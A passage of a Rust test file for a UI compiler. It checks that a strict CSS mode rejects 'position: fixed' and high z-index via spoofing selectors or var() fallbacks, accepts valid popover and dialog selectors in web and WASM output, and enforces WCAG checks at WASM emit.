        &parser::parse(all_overlay_surfaces).unwrap(),
        &empty_policy(&["hybrid"]),
        Profile::Uix1,
        strict_opts,
    )
    .expect("multi-surface actor targeting only overlay=\"true\" slots must pass");

    // 6. Strict top-layer selector parsing: reject :not(dialog), :not([popover]),
    //    :has([popover]), [data-x="[popover]"], [data-popover="true"], mixed comma lists,
    //    and invalid popover values — both via source-authored compilation and direct
    //    strict helper checks for syntax outside the regular grammar.
    for bad_source_sel in [
        ":not(dialog)",
        ":not([popover])",
        "div:not([popover])",
        r#"div[data-popover="true"]"#,
        "dialog .spoof",
        "dialog > .spoof",
        "div[popover] .spoof",
        "dialog, .spoof",
        "div[popover], span",
    ] {
        let src = format!(
            r#"app "BadTopLayer" {{ layout workspace; style {{ {bad_source_sel} {{ position: fixed; }} }} actor main {{ view {{ <div class="spoof">X</div> }} }} }}"#
        );
        let parsed = parser::parse(&src).unwrap();
        assert!(
            check_profile_with_options(
                &parsed,
                &empty_policy(&["main"]),
                Profile::Legacy,
                strict_opts
            )
            .is_err(),
            "source selector `{bad_source_sel}` must NOT bypass --strict-css position: fixed"
        );
    }
    // Invalid popover values are rejected by regular CSS selector parsing itself.
    for bad_popover_val in [
        r#"div[popover="invalid"]"#,
        r#"div[popover="true"]"#,
        r#"div[popover=""]"#,
        r#"div[popover^="a"]"#,
    ] {
        let src = format!(
            r#"app "BadPopoverVal" {{ layout workspace; style {{ {bad_popover_val} {{ color: #111111; }} }} actor main {{ view {{ <div popover="auto">X</div> }} }} }}"#
        );
        assert!(
            parser::parse(&src).is_err(),
            "invalid popover attribute selector `{bad_popover_val}` must be rejected at parse time"
        );
    }
    // Direct defense-in-depth check on strict helper for syntax outside regular CSS grammar.
    let mut base_prog = parser::parse(
        r#"app "TopLayerSelectors" { layout workspace; style { .x { position: relative; } } actor main { view { <div class="x">X</div> } } }"#,
    )
    .unwrap();
    for bad_sel in [
        "div:has([popover])",
        r#"[role="[popover]"]"#,
        r#"div[popover="evil"]"#,
    ] {
        base_prog.styles[0].selector = bad_sel.into();
        base_prog.styles[0].properties = vec![("position".into(), "fixed".into())];
        assert!(
            css::strict::validate_program(&base_prog).is_err(),
            "selector `{bad_sel}` must NOT bypass --strict-css position: fixed"
        );
    }

    // 7. P2-01: ALL valid native popover & dialog selectors must pass through full
    //    source-authored compilation (global, scoped, and isolated_style) in BOTH
    //    Classic Web and WASM under --strict-css without AST mutation!
    let popover_source = r#"
app "SourcePopoverStrict" {
  layout workspace {
    <main>
      <actor-slot name="main_slot" />
    </main>
  }
  style {
    .menu[popover] { position: fixed; z-index: 40; }
    div[popover] { position: fixed; z-index: 41; }
    div[popover="auto"] { position: fixed; z-index: 42; }
    div[popover="manual"] { position: fixed; z-index: 43; }
    div[popover="hint"] { position: fixed; z-index: 44; }
    div.menu[ popover = "auto" ]:hover { position: fixed; z-index: 45; }
    dialog.ui-dialog[open], div[popover] { position: fixed; z-index: 46; }
  }
  component ScopedMenu {
    prop open: bool;
    scoped style {
      .panel[popover="manual"] { position: fixed; z-index: 47; }
    }
    view {
      <div class="panel">Scoped popover</div>
    }
  }
  actor main isolated_style {
    state open: bool = false;
    ref trigger: element_ref<focusable>;
    action toggle() { set open = !open; }
    style {
      div[popover="hint"] { position: fixed; z-index: 48; }
    }
    view in main_slot {
      <div>
        <button type="button" ref={trigger} on:click={toggle()}>Open</button>
        <div class="menu" popover={open} anchor={trigger} on:cancel={toggle()}>Menu</div>
        <ScopedMenu open={open}></ScopedMenu>
      </div>
    }
  }
}
"#;
    let main_policy = empty_policy(&["main"]);
    let parsed_pop = parser::parse(popover_source).expect("source-authored popover CSS must parse");
    let checked_pop =
        check_profile_with_options(&parsed_pop, &main_policy, Profile::Uix1, strict_opts)
            .expect("source-authored popover selectors must pass UIX1 --strict-css");
    let web_pop = web::emit(&checked_pop);
    let wasm_pop = compile_wasm(
        popover_source,
        &main_policy,
        Profile::Uix1,
        &WasmEmitOptions {
            strict_css: true,
            ..WasmEmitOptions::default()
        },
    )
    .expect("source-authored popover selectors must compile to WASM under --strict-css");
    for (target_name, css_out) in [
        ("classic web", web_pop.files["app.css"].as_str()),
        ("wasm", wasm_pop.app_css.as_str()),
    ] {
        for expected in [
            ".menu[popover]{position:fixed;z-index:40;}",
            "div[popover]{position:fixed;z-index:41;}",
            r#"div[popover="auto"]{position:fixed;z-index:42;}"#,
            r#"div[popover="manual"]{position:fixed;z-index:43;}"#,
            r#"div[popover="hint"]{position:fixed;z-index:44;}"#,
            r#"div.menu[ popover = "auto" ]:hover{position:fixed;z-index:45;}"#,
            "dialog.ui-dialog[open], div[popover]{position:fixed;z-index:46;}",
            r#"[data-wodget-slot="main_slot"] div[popover="hint"]{position:fixed;z-index:48;}"#,
        ] {
            assert!(
                css_out.contains(expected),
                "{target_name} emitted CSS missing `{expected}`:\n{css_out}"
            );
        }
        assert!(
            css_out.contains(r#".panel[popover="manual"][data-w-s="s"#),
            "{target_name} emitted CSS missing scoped popover rule:\n{css_out}"
        );
    }
    // Also verify unanchored `dialog[open], div[popover]` under Legacy profile (Classic Web + WASM).
    let legacy_list = r#"
app "LegacyTopLayerList" {
  layout workspace;
  style {
    dialog[open], div[popover] { position: fixed; z-index: 46; }
  }
  actor main { view { <div>Ok</div> } }
}
"#;
    let parsed_legacy_list = parser::parse(legacy_list).unwrap();
    let checked_legacy_list = check_profile_with_options(
        &parsed_legacy_list,
        &main_policy,
        Profile::Legacy,
        strict_opts,
    )
    .expect("Legacy profile must admit dialog[open], div[popover]");
    assert!(
        web::emit(&checked_legacy_list).files["app.css"]
            .contains("dialog[open], div[popover]{position:fixed;z-index:46;}")
    );
}

#[test]
fn p1_2_strict_css_evaluates_var_fallbacks_even_when_defined_and_preserves_case() {
    let policy = empty_policy(&["main"]);
    let strict_opts = CheckOptions {
        strict_css: true,
        require_wcag_aa: false,
    };

    // 1. `--pos: relative` defined on `.other`, but `.target` has `var(--pos, fixed)` -> REJECTED!
    let defined_with_fixed_fallback = r#"
app "DefinedWithFixedFallback" {
  layout workspace;
  style {
    .other { --pos: relative; }
    .target { position: var(--pos, fixed); }
  }
  actor main { view { <div class="target">T</div> } }
}
"#;
    let err1 = check_profile_with_options(
        &parser::parse(defined_with_fixed_fallback).unwrap(),
        &policy,
        Profile::Uix1,
        strict_opts,
    )
    .err()
    .expect("must evaluate fallback even when custom property is defined elsewhere");
    assert_eq!(err1.code, "STRICT_CSS_POSITION_FIXED");

    // 2. `--z: 1` defined on `.other`, `.target` has `z-index: var(--z, 9999)` -> REJECTED!
    let defined_with_z_fallback = r#"
app "DefinedWithZFallback" {
  layout workspace;
  style {
    .other { --z: 1; }
    .target { z-index: var(--z, 9999); }
  }
  actor main { view { <div class="target">T</div> } }
}
"#;
    let err2 = check_profile_with_options(
        &parser::parse(defined_with_z_fallback).unwrap(),
        &policy,
        Profile::Uix1,
        strict_opts,
    )
    .err()
    .expect("must reject unsafe z-index fallback even when --z is defined as 1");
    assert_eq!(err2.code, "STRICT_CSS_Z_INDEX");

    // 3. Nested fallback `var(--a, var(--b, fixed))` where both `--a` and `--b` are `relative` -> REJECTED!
    let nested_fallback = r#"
app "NestedFallback" {
  layout workspace;
  style {
    .other { --a: relative; --b: relative; }
    .target { position: var(--a, var(--b, fixed)); }
  }
  actor main { view { <div class="target">T</div> } }
}
"#;
    let err3 = check_profile_with_options(
        &parser::parse(nested_fallback).unwrap(),
        &policy,
        Profile::Uix1,
        strict_opts,
    )
    .err()
    .expect("must evaluate nested fallbacks");
    assert_eq!(err3.code, "STRICT_CSS_POSITION_FIXED");

    // 4. Safe definition AND safe fallback -> ADMITTED!
    let safe_both = r#"
app "SafeBoth" {
  layout workspace;
  style {
    .other { --pos: relative; --z: 1; }
    .target { position: var(--pos, relative); z-index: var(--z, 0); }
  }
  actor main { view { <div class="target">T</div> } }
}
"#;
    check_profile_with_options(
        &parser::parse(safe_both).unwrap(),
        &policy,
        Profile::Uix1,
        strict_opts,
    )
    .expect("safe defined var + safe fallback must pass");

    // 5. Case-sensitive custom property names: `--Pos` != `--pos`!
    let mut case_prog = parser::parse(
        r#"app "CaseVars" { layout workspace; style { .target { position: relative; } } actor main { view { <div class="target">T</div> } } }"#,
    )
    .unwrap();
    case_prog.styles[0].properties = vec![
        ("--Pos".into(), "fixed".into()),
        ("position".into(), "var(--pos, relative)".into()),
    ];
    assert!(
        css::strict::validate_program(&case_prog).is_ok(),
        "--Pos must not collide with lowercase --pos"
    );

    case_prog.styles[0].properties = vec![
        ("--Pos".into(), "fixed".into()),
        ("position".into(), "var(--Pos, relative)".into()),
    ];
    assert_eq!(
        css::strict::validate_program(&case_prog).unwrap_err().code,
        "STRICT_CSS_POSITION_FIXED"
    );

    case_prog.styles[0].properties = vec![
        ("--Pos".into(), "relative".into()),
        ("position".into(), "var(--pos, fixed)".into()),
    ];
    assert_eq!(
        css::strict::validate_program(&case_prog).unwrap_err().code,
        "STRICT_CSS_POSITION_FIXED"
    );

    // 6. Compound expression `var(--a) var(--b)` fails closed.
    case_prog.styles[0].properties = vec![
        ("--a".into(), "relative".into()),
        ("--b".into(), "relative".into()),
        ("position".into(), "var(--a) var(--b)".into()),
    ];
    assert_eq!(
        css::strict::validate_program(&case_prog).unwrap_err().code,
        "STRICT_CSS_POSITION_FIXED"
    );
}

#[test]
fn p1_3_public_wasm_emit_entrypoints_enforce_strict_css_and_require_wcag_aa() {
    let policy = empty_policy(&["main"]);

    // 1. Default-checked program with `position: fixed` rejected by `wasm::emit_bundle` & `emit_bundle_with_approval`
    let bad_fixed_src = r#"
app "DirectEmitStrictCss" {
  layout workspace;
  style { .spoof { position: fixed; } }
  actor main { view { <div class="spoof">Spoof</div> } }
}
"#;
    let parsed_fixed = parser::parse(bad_fixed_src).unwrap();
    let checked_fixed = check_profile(&parsed_fixed, &policy, Profile::Uix1)
        .expect("default check succeeds without --strict-css");
    let strict_wasm_opts = WasmEmitOptions {
        strict_css: true,
        ..WasmEmitOptions::default()
    };
    let err_emit = wasm::emit_bundle(&checked_fixed, Some(&policy), &strict_wasm_opts)
        .err()
        .expect("emit_bundle must enforce WasmEmitOptions.strict_css");
    assert_eq!(err_emit.code, "STRICT_CSS_POSITION_FIXED");
    assert!(err_emit.line > 0, "diagnostic should be source-located");

    let err_approval =
        wasm::emit_bundle_with_approval(&checked_fixed, Some(&policy), None, &strict_wasm_opts)
            .err()
            .expect("emit_bundle_with_approval must enforce WasmEmitOptions.strict_css");
    assert_eq!(err_approval.code, "STRICT_CSS_POSITION_FIXED");

    // 2. Default-checked program with unnamed `<button>` rejected by `wasm::emit_bundle` when `require_wcag_aa: true`
    let bad_a11y_src = r#"
app "DirectEmitWcag" {
  layout workspace { <main><actor-slot name="main_slot" /></main> }
  actor main {
    view in main_slot {
      <div>
        <h1>Title</h1>
        <button type="button"></button>
      </div>
    }
  }
}
"#;
    let parsed_a11y = parser::parse(bad_a11y_src).unwrap();
    let checked_a11y = check_profile(&parsed_a11y, &policy, Profile::Uix1)
        .expect("default check emits warnings without --require-wcag-aa");
    let wcag_wasm_opts = WasmEmitOptions {
        require_wcag_aa: true,
        ..WasmEmitOptions::default()
    };
    let err_wcag = wasm::emit_bundle(&checked_a11y, Some(&policy), &wcag_wasm_opts)
        .err()
        .expect("emit_bundle must enforce WasmEmitOptions.require_wcag_aa");
    assert_eq!(err_wcag.code, "A11Y_INTERACTIVE_NAME");
    assert!(
        err_wcag.line > 0,
        "WCAG diagnostic should be source-located"
    );

    // 3. Default-checked compliant program succeeds under `emit_bundle` with both flags enabled
    //    and reports `require_wcag_aa: true` on the emitted ledger.
    let compliant_src = r#"
app "DirectEmitCompliant" {
  layout workspace { <main><actor-slot name="main_slot" /></main> }
  actor main {
    view in main_slot {
      <div>
        <h1>Compliant</h1>
        <p>Accessible content</p>
      </div>
    }
  }
}
"#;
    let parsed_ok = parser::parse(compliant_src).unwrap();
    let checked_ok = check_profile(&parsed_ok, &policy, Profile::Uix1).unwrap();
    let both_opts = WasmEmitOptions {
        strict_css: true,
        require_wcag_aa: true,
        ..WasmEmitOptions::default()
    };
    let bundle = wasm::emit_bundle(&checked_ok, Some(&policy), &both_opts)
        .expect("compliant app must pass direct emit_bundle with strict_css + require_wcag_aa");
    assert!(bundle.a11y_ledger.require_wcag_aa);
    assert!(bundle.a11y_ledger.tier1_static.passed);
}
